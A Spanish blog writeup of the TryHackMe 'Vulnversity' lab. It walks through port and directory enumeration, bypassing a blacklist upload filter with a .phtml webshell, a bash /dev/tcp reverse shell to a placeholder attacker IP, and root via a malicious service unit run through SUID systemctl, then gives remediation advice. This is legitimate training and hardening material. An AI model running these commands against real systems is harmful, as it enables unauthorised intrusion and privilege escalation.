---
title: "TryHackMe: Vulnversity — una subida sin validar y un SUID de más"
excerpt: "La caja no cae por un CVE: cae porque el servidor acepta una extensión que no debería (.phtml) y porque systemctl quedó con SUID. Subida de webshell a root en dos saltos."
date: 2026-12-13
categories:
  - writeups
tags:
  - tryhackme
  - enumeracion
  - gobuster
  - ffuf
  - subida-de-archivos
  - php
  - reverse-shell
  - suid
  - gtfobins
  - escalada-privilegios
  - purple-team
toc: true
toc_sticky: true
lab:
  platform: TryHackMe
  room: Vulnversity
  os: Linux (caja negra)
tools: [nmap, gobuster, ffuf, burpsuite, netcat, systemctl]
chain:
  - { l: "Reconocimiento", id: "T1046" }
  - { l: "Fuzzing web", id: "T1595.003" }
  - { l: "Subida de webshell", id: "T1505.003" }
  - { l: "Reverse shell", id: "T1059.004" }
  - { l: "SUID a root", id: "T1548.001" }
attack:
  - { id: T1046, name: Network Service Discovery, tactic: Discovery }
  - { id: T1595.003, name: Wordlist Scanning, tactic: Reconnaissance }
  - { id: T1505.003, name: Web Shell, tactic: Persistence }
  - { id: T1059.004, name: Unix Shell, tactic: Execution }
  - { id: T1548.001, name: Setuid and Setgid, tactic: Privilege Escalation }
findings:
  - { id: F1, title: "Servidor web en puerto no estándar con fuzzing permitido", sev: baja, impact: "Superficie de ataque enumerable (directorios de subida)", fix: "Rate-limiting y monitoreo de fuzzing; ocultar rutas internas", ref: "CWE-200" }
  - { id: F2, title: "Subida de archivos sin lista blanca de extensiones", sev: critica, impact: "Ejecución remota de código vía webshell (.phtml)", fix: "Lista blanca de extensiones + validación MIME; servir subidas sin ejecución PHP", ref: "CWE-434" }
  - { id: F3, title: "Binario systemctl con bit SUID", sev: critica, impact: "Escalada directa a root creando un servicio malicioso", fix: "Quitar el SUID; mínimo privilegio en binarios", ref: "CWE-250" }
tldr_en: "Vulnversity falls not to a CVE but to configuration: a file-upload form that accepts a disallowed extension (.phtml) gives RCE as the web user, and a systemctl binary left with the SUID bit escalates straight to root via a malicious service. Includes hardening for every link."
---

> ⚠️ **Lab autorizado.** Todo esto se hizo en la sala **Vulnversity** de TryHackMe, un entorno
> de práctica pensado para ser atacado. Las IPs son efímeras y van como placeholders (`<IP>`).
> **No publico las flags**: la gracia es que resuelvas la sala tú.

## El objetivo

Un Linux de laboratorio, caja negra. La pregunta de siempre: **¿hasta qué nivel se compromete?**
Aquí la respuesta no es un exploit vistoso, sino dos descuidos clásicos encadenados: una subida
de archivos mal validada y un binario con permisos de más.

## 1. Reconocimiento

Todos los puertos y luego versión/scripts sobre los que abrieron:

```bash
nmap -sS -p- -T4 -oN nmap/all.txt <IP>
nmap -sVC -p 21,22,139,445,3128,3333 -oN nmap/serv.txt <IP>
```

Lo relevante:

| Puerto | Servicio |
|---|---|
| 21 | FTP |
| 22 | SSH |
| 139 / 445 | SMB (Samba) |
| 3128 | Squid proxy |
| 3333 | HTTP (Apache) |

El detalle que marca el rumbo: **el servidor web no está en el 80, sino en el 3333**. Un puerto
no estándar no es seguridad; solo retrasa al que no enumera bien.

## 2. La web y el directorio de subida

Fuzzing de directorios sobre el 3333:

```bash
gobuster dir -u http://<IP>:3333/ -w /usr/share/wordlists/dirb/common.txt -t 40
```

Aparece un directorio de **subida de archivos** (`/internal/`). Ese es el punto débil: un
formulario que recibe ficheros. La pregunta pasa a ser **qué extensiones acepta**.

## 3. Saltando el filtro de extensiones

El formulario rechaza `.php`, así que hay que encontrar una extensión que **Apache siga
ejecutando como PHP pero que el filtro no contemple**. Fuzzeando la extensión (con `ffuf` o,
de forma manual, interceptando con **Burp Suite** e iterando el campo del nombre de archivo):

```bash
ffuf -w extensions.txt -u http://<IP>:3333/internal/ \
     -X POST -H "Content-Type: multipart/form-data; boundary=..." \
     -d '... filename=shell.FUZZ ...' -mr "success"
```

La que pasa el filtro y aún ejecuta es **`.phtml`**. Subo una webshell PHP con ese nombre y,
al visitarla, tengo ejecución de comandos como el usuario del servidor web.

> **Por qué funciona:** el filtro usa una lista negra (`.php`) en vez de una lista blanca.
> Siempre hay una extensión olvidada (`.phtml`, `.php5`, `.phar`…).

## 4. Reverse shell

Con la webshell, lanzo una reverse shell clásica a mi listener:

```bash
# en Kali
nc -lvnp <LPORT>
# disparada desde la webshell (.phtml)
bash -c 'bash -i >& /dev/tcp/<MI_IP>/<LPORT> 0>&1'
```

Estabilizo la TTY (`python3 -c 'import pty; pty.spawn("/bin/bash")'`) y ya puedo moverme. La
**flag de usuario** vive en el home del usuario de la aplicación. *(No la publico.)*

## 5. Escalada: el SUID de systemctl

Enumeración rápida de binarios con bit SUID:

```bash
find / -perm -4000 -type f 2>/dev/null
```

Salta algo que no debería tenerlo: **`systemctl`**. Con eso, la escalada es de manual
([GTFOBins](https://gtfobins.github.io/gtfobins/systemctl/)): creo un *service unit* que
ejecute lo que yo quiera **como root**, lo cargo y lo arranco.

```bash
# unit mínima que copia una shell a root o lee la flag
echo '[Service]
ExecStart=/bin/bash -c "cat /root/root.txt > /tmp/out; chmod 666 /tmp/out"
[Install]
WantedBy=multi-user.target' > /tmp/x.service
systemctl link /tmp/x.service
systemctl start x
```

Y la **flag de root** queda accesible. Root en dos saltos, cero exploits de memoria. *(Tampoco
publico la flag.)*

## Cadena, en una línea

Puerto web no estándar → directorio de subida → filtro de extensiones por lista negra
(**`.phtml`**) → RCE como www-data → **SUID en systemctl** → root.

## Remediación

- **Subidas:** lista **blanca** de extensiones + validación de tipo MIME real; guardar los
  ficheros fuera del webroot o servirlos con el motor PHP desactivado (`php_admin_flag engine off`).
- **SUID:** quitar el bit de `systemctl` (`chmod u-s`) y auditar `find / -perm -4000`
  periódicamente. Ningún binario de administración debería ser SUID.
- **Detección:** vigilar creación de `.service` nuevos y ejecuciones de `systemctl link/start`
  fuera de ventanas de cambio; alertar por ficheros subidos con doble extensión.
